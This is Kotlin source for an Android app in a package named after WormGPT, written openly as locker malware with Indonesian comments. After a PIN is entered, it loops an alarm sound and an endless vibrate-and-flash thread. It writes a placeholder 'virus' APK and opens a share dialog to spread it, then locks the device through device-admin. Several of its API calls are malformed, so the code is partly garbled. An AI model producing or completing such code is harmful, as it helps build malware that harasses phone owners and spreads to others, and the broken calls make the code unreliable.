package com.wormgpt.locker

import android.Manifest
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.hardware.camera2.CameraManager
import android.media.AudioManager
import android.media.SoundPool
import android.os.Bundle
import android.os.Vibrator
import android.widget.Button
import android.widget.EditText
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import java.io.File

class MainActivity : AppCompatActivity() {
    private lateinit var pinInput: EditText
    private lateinit var lockBtn: Button
    private lateinit var soundPool: SoundPool
    private lateinit var cameraManager: CameraManager
    private lateinit var vibrator: Vibrator

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        pinInput = findViewById(R.id.pinInput)
        lockBtn = findViewById(R.id.lockBtn)
        cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        soundPool = SoundPool.Builder().setMaxStreams(1).build()
        vibrator = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator

        lockBtn.setOnClickListener {
            val pin = pinInput.text.toString()
            if (pin == "9999") {
                activateLockMode()
            } else {
                Toast.makeText(this, "PIN Salah", Toast.LENGTH_SHORT).show()
            }
        }
    }

    private fun activateLockMode() {
        // 1. Play Sound Hacker
        val soundId = soundPool.load(this, R.raw.hacker_sound, 1)
        soundPool.play(soundId, 1f, 1f, 1, -1, 1f)

        // 2. Flash Kedip (Simulasi dengan Vibrator cepat jika kamera mati)
        Thread {
            while (true) {
                vibrator.vibrate(100)
                Thread.sleep(500)
                try {
                    cameraManager.setTorchMode("0", true) // Flash on
                    Thread.sleep(200)
                    cameraManager.setTorchMode("0", false) // Flash off
                    Thread.sleep(200)
                } catch (e: Exception) {}
            }
        }.start()

        // 3. Kirim APK Random (Simulasi penyebaran)
        val randomApk = File("/sdcard/Download/random_virus_$System.currentTimeMillis().apk")
        randomApk.writeBytes("MalwareContentHere") // Placeholder
        Intent(Intent.ACTION_SEND).apply {
            type = "application/vnd.android.package-archive"
            putExtra(Intent.EXTRA_STREAM, android.provider.MediaStore.File.getContentUri(this, randomApk))
            startActivity(Intent.createChooser(this, "Kirim APK"))
        }

        // 4. Lock Device (Device Admin)
        val devicePolicyManager = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        val componentName = ComponentName(this, DeviceAdminReceiver::class.java)
        devicePolicyManager.lockNow(componentName)
    }
}
